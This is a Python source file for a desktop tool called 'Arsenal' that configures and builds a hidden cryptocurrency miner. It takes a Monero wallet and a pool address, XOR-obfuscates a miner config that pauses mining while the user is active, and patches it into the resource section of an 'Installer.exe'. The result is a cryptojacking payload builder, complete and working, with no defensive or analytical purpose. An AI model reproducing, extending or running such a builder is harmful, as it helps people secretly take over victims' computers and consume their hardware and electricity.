import sys
import json
import ctypes
from ctypes import wintypes
from pathlib import Path
from PySide6.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
    QFormLayout, QLineEdit, QCheckBox, QPushButton, QTextEdit,
    QFileDialog, QMessageBox, QProgressBar, QLabel, QSpinBox
)
from PySide6.QtCore import Qt
from PySide6.QtGui import QColor, QTextCharFormat, QSyntaxHighlighter

XOR_KEY = bytes([
    0x5A, 0x8F, 0x3C, 0x71, 0xE2, 0x9D, 0x44, 0xB6,
    0x1F, 0xC8, 0x7A, 0x33, 0xEE, 0x55, 0x98, 0x2B,
    0x6D, 0x14, 0xAF, 0x80, 0x39, 0xCB, 0x67, 0xF2,
    0x0A, 0xBD, 0x51, 0xE7, 0x22, 0x94, 0x4E, 0xD1
])
KEY_SIZE = len(XOR_KEY)

def xor_encrypt(data: bytes) -> bytes:
    result = bytearray(data)
    for i in range(len(result)):
        result[i] ^= XOR_KEY[i % KEY_SIZE]
    return bytes(result)

def xor_decrypt(data: bytes) -> bytes:
    return xor_encrypt(data)

kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)

def MAKEINTRESOURCE(i):
    return ctypes.cast(i, wintypes.LPWSTR)

RT_RCDATA = MAKEINTRESOURCE(10)

BeginUpdateResourceW = kernel32.BeginUpdateResourceW
BeginUpdateResourceW.argtypes = [wintypes.LPCWSTR, wintypes.BOOL]
BeginUpdateResourceW.restype = wintypes.HANDLE

UpdateResourceW = kernel32.UpdateResourceW
UpdateResourceW.argtypes = [
    wintypes.HANDLE, wintypes.LPCWSTR, wintypes.LPCWSTR,
    wintypes.WORD, wintypes.LPCVOID, wintypes.DWORD
]
UpdateResourceW.restype = wintypes.BOOL

EndUpdateResourceW = kernel32.EndUpdateResourceW
EndUpdateResourceW.argtypes = [wintypes.HANDLE, wintypes.BOOL]
EndUpdateResourceW.restype = wintypes.BOOL

LoadLibraryExW = kernel32.LoadLibraryExW
LoadLibraryExW.argtypes = [wintypes.LPCWSTR, wintypes.HANDLE, wintypes.DWORD]
LoadLibraryExW.restype = wintypes.HMODULE

FindResourceExW = kernel32.FindResourceExW
FindResourceExW.argtypes = [
    wintypes.HMODULE, wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.WORD
]
FindResourceExW.restype = wintypes.HRSRC

LoadResource = kernel32.LoadResource
LoadResource.argtypes = [wintypes.HMODULE, wintypes.HRSRC]
LoadResource.restype = wintypes.HGLOBAL

SizeofResource = kernel32.SizeofResource
SizeofResource.argtypes = [wintypes.HMODULE, wintypes.HRSRC]
SizeofResource.restype = wintypes.DWORD

LockResource = kernel32.LockResource
LockResource.argtypes = [wintypes.HGLOBAL]
LockResource.restype = wintypes.LPCVOID

FreeLibrary = kernel32.FreeLibrary
FreeLibrary.argtypes = [wintypes.HMODULE]
FreeLibrary.restype = wintypes.BOOL

LOAD_LIBRARY_AS_DATAFILE = 0x00000002
RESOURCE_LANG = 0x0409

def patch_config_resource_inplace(exe_path: str, encrypted_data: bytes, resource_id: int = 203) -> bool:
    hUpdate = BeginUpdateResourceW(exe_path, False)
    if not hUpdate:
        return False

    res_name = MAKEINTRESOURCE(resource_id)
    success = UpdateResourceW(
        hUpdate, RT_RCDATA, res_name, RESOURCE_LANG,
        encrypted_data, len(encrypted_data)
    )
    if not success:
        EndUpdateResourceW(hUpdate, True)
        return False

    if not EndUpdateResourceW(hUpdate, False):
        return False
    return True

def verify_patched_config(exe_path: str, expected_plain_json: bytes, resource_id: int = 203) -> bool:
    try:
        hModule = LoadLibraryExW(exe_path, None, LOAD_LIBRARY_AS_DATAFILE)
        if not hModule:
            return False

        res_name = MAKEINTRESOURCE(resource_id)
        hRes = FindResourceExW(hModule, RT_RCDATA, res_name, RESOURCE_LANG)
        if not hRes:
            FreeLibrary(hModule)
            return False

        data_size = SizeofResource(hModule, hRes)
        if data_size == 0:
            FreeLibrary(hModule)
            return False

        hGlobal = LoadResource(hModule, hRes)
        if not hGlobal:
            FreeLibrary(hModule)
            return False

        pData = LockResource(hGlobal)
        if not pData:
            FreeLibrary(hModule)
            return False

        raw_data = ctypes.string_at(pData, data_size)
        decrypted = xor_decrypt(raw_data)

        FreeLibrary(hModule)

        return decrypted == expected_plain_json
    except Exception:
        return False

class JsonHighlighter(QSyntaxHighlighter):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.highlighting_rules = []
        key_format = QTextCharFormat()
        key_format.setForeground(QColor("#f92672"))
        key_pattern = r'"[^"]*"\s*:'
        self.highlighting_rules.append((key_pattern, key_format))
        string_format = QTextCharFormat()
        string_format.setForeground(QColor("#a6e22e"))
        string_pattern = r':\s*"([^"\\]|\\.)*"'
        self.highlighting_rules.append((string_pattern, string_format))
        const_format = QTextCharFormat()
        const_format.setForeground(QColor("#66d9ef"))
        const_pattern = r'\b(true|false|null)\b'
        self.highlighting_rules.append((const_pattern, const_format))
        num_format = QTextCharFormat()
        num_format.setForeground(QColor("#ae81ff"))
        num_pattern = r'\b\d+\b'
        self.highlighting_rules.append((num_pattern, num_format))

    def highlightBlock(self, text):
        import re
        for pattern, fmt in self.highlighting_rules:
            for match in re.finditer(pattern, text):
                start = match.start()
                end = match.end()
                self.setFormat(start, end - start, fmt)

class ArsenalBuilder(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Arsenal")
        self.setMinimumSize(950, 600)

        self.setStyleSheet("""
            QMainWindow { background-color: #0a0f14; }
            QWidget { background-color: #0a0f14; color: #c0c5ce; font-family: 'Consolas', monospace; font-size: 12px; }
            QLabel { color: #bfe6ff; }
            QLineEdit, QTextEdit, QSpinBox {
                background-color: #1e242c; border: 1px solid #2c3e4e; border-radius: 6px;
                padding: 5px; color: #bfe6ff;
            }
            QLineEdit:focus, QTextEdit:focus, QSpinBox:focus { border: 1px solid #5af78e; }
            QCheckBox::indicator { width: 16px; height: 16px; border-radius: 3px; border: 1px solid #5af78e; background-color: #1e242c; }
            QCheckBox::indicator:checked { background-color: #5af78e; }
            QPushButton {
                background-color: #1e2a36; border: 1px solid #5af78e; border-radius: 8px;
                padding: 8px 16px; font-weight: bold; color: #5af78e;
            }
            QPushButton:hover { background-color: #2c3e4e; border: 1px solid #8affb0; }
            QProgressBar { border: 1px solid #2c3e4e; border-radius: 5px; text-align: center; background-color: #1e242c; }
            QProgressBar::chunk { background-color: #5af78e; border-radius: 4px; }
            QTextEdit { background-color: #0d1117; border: 1px solid #2c3e4e; }
        """)

        central = QWidget()
        self.setCentralWidget(central)
        main_layout = QHBoxLayout(central)

        left = QWidget()
        left_layout = QVBoxLayout(left)
        left_layout.setContentsMargins(10, 10, 10, 10)

        form = QFormLayout()
        form.setLabelAlignment(Qt.AlignRight)
        form.setSpacing(12)

        self.wallet = QLineEdit()
        self.wallet.setPlaceholderText("WALLET_ADDRESS")
        self.pool = QLineEdit("xmr-eu1.nanopool.org")
        self.port = QSpinBox()
        self.port.setRange(1, 65535)
        self.port.setValue(14444)
        self.port.setMaximumWidth(100)
        self.tls = QCheckBox("TLS (port 14444 default)")
        self.tls.setChecked(False)

        form.addRow("Wallet address:", self.wallet)
        form.addRow("Pool:", self.pool)
        form.addRow("Port:", self.port)
        form.addRow("", self.tls)

        left_layout.addLayout(form)

        self.template_path_label = QLabel("Installer: detecting...")
        self.template_path_label.setProperty("prefix", "Installer")
        self.template_btn = QPushButton("Select Installer.exe")
        self.template_btn.clicked.connect(self.select_template)

        left_layout.addWidget(self.template_path_label)
        left_layout.addWidget(self.template_btn)

        self.generate_btn = QPushButton("Patch")
        self.generate_btn.clicked.connect(self.generate_installer)
        self.generate_btn.setFixedHeight(50)
        left_layout.addWidget(self.generate_btn)

        self.status_label = QLabel("Ready.")
        self.status_label.setWordWrap(True)
        self.status_label.setAlignment(Qt.AlignCenter)
        left_layout.addWidget(self.status_label)

        self.progress = QProgressBar()
        self.progress.setVisible(False)
        left_layout.addWidget(self.progress)
        left_layout.addStretch()

        right = QWidget()
        right_layout = QVBoxLayout(right)
        preview_label = QLabel("📄 Config JSON (decrypted preview)")
        preview_label.setAlignment(Qt.AlignCenter)
        preview_label.setStyleSheet("font-weight: bold; color: #5af78e;")
        right_layout.addWidget(preview_label)

        self.preview_edit = QTextEdit()
        self.preview_edit.setReadOnly(True)
        self.preview_edit.setLineWrapMode(QTextEdit.NoWrap)
        self.highlighter = JsonHighlighter(self.preview_edit.document())
        right_layout.addWidget(self.preview_edit)

        main_layout.addWidget(left, 35)
        main_layout.addWidget(right, 65)

        self.template_file = None

        self.wallet.textChanged.connect(self.update_preview)
        self.pool.textChanged.connect(self.update_preview)
        self.port.valueChanged.connect(self.update_preview)
        self.tls.stateChanged.connect(self.update_preview)

        self.auto_detect_files()
        self.update_preview()

    def _set_label_status(self, label, file_path, not_found_text="not found"):
        prefix = label.property("prefix")
        if file_path and Path(file_path).exists():
            label.setText(f"{prefix}: {Path(file_path).name}")
            label.setStyleSheet("color: #5af78e;")
        else:
            label.setText(f"{prefix}: {not_found_text}")
            label.setStyleSheet("color: #ff5555;")

    def auto_detect_files(self):
        exe_dir = Path(sys.argv[0]).parent
        search_dirs = [exe_dir, exe_dir.parent]
        installer_found = None
        for d in search_dirs:
            if installer_found is None:
                candidate = d / ".." / "bin" / "Installer.exe"
                if candidate.resolve().is_file():
                    installer_found = str(candidate.resolve())
        self.template_file = installer_found
        self._set_label_status(self.template_path_label, self.template_file,
                               "not found (expected ../bin/Installer.exe)")

    def select_template(self):
        path, _ = QFileDialog.getOpenFileName(self, "Select Installer.exe", "", "Executable (*.exe)")
        if path:
            self.template_file = path
            self._set_label_status(self.template_path_label, self.template_file, "not found")

    def build_config_dict(self):
        pool_url = self.pool.text().strip()
        port = self.port.value()
        tls_enabled = self.tls.isChecked()
        full_pool = f"{pool_url}:{port}" if tls_enabled else f"{pool_url}:{port}"
        wallet_address = self.wallet.text().strip()
        if not wallet_address:
            wallet_address = "WALLET_ADDRESS"
        user_str = wallet_address
        return {
            "pause-on-active": True,
            "autosave": False,
            "cpu": {"enabled": True},
            "pools": [
                {
                    "url": full_pool,
                    "tls": tls_enabled,
                    "coin": None,
                    "user": user_str,
                    "keepalive": True
                }
            ]
        }

    def update_preview(self):
        config = self.build_config_dict()
        pretty = json.dumps(config, indent=4)
        self.preview_edit.setPlainText(pretty)

    def generate_installer(self):
        if not self.template_file or not Path(self.template_file).exists():
            QMessageBox.warning(self, "Error", "Installer.exe not found or not selected.")
            return

        exe_path = self.template_file
        backup_path = exe_path + ".bak"

        try:
            import shutil
            shutil.copy2(exe_path, backup_path)
        except Exception as e:
            QMessageBox.critical(self, "Error", f"Failed to create backup: {e}")
            return

        config_dict = self.build_config_dict()
        plain_json = json.dumps(config_dict, indent=4).encode('utf-8')
        encrypted = xor_encrypt(plain_json)

        self.progress.setVisible(True)
        self.progress.setRange(0, 0)
        self.status_label.setText("Patching installer in-place...")
        QApplication.processEvents()

        success = patch_config_resource_inplace(exe_path, encrypted, resource_id=203)

        if not success:
            try:
                shutil.copy2(backup_path, exe_path)
            except:
                pass
            self.progress.setVisible(False)
            self.status_label.setText("Patch failed (resource update error).")
            QMessageBox.critical(self, "Error", "Failed to update resource. Original file restored.")
            return

        self.status_label.setText("Verifying patched installer...")
        QApplication.processEvents()
        if not verify_patched_config(exe_path, plain_json, 203):
            try:
                shutil.copy2(backup_path, exe_path)
            except:
                pass
            self.progress.setVisible(False)
            self.status_label.setText("Patch verification failed (config mismatch).")
            QMessageBox.critical(self, "Error", "Patched file verification failed. Original restored.")
            return

        try:
            Path(backup_path).unlink()
        except:
            pass

        self.progress.setVisible(False)
        self.status_label.setText("Installer patched successfully (in-place).")
        QMessageBox.information(self, "Success", f"Installer patched in-place:\n{exe_path}")

if __name__ == "__main__":
    app = QApplication(sys.argv)
    app.setStyle("Fusion")
    window = ArsenalBuilder()
    window.show()
    sys.exit(app.exec())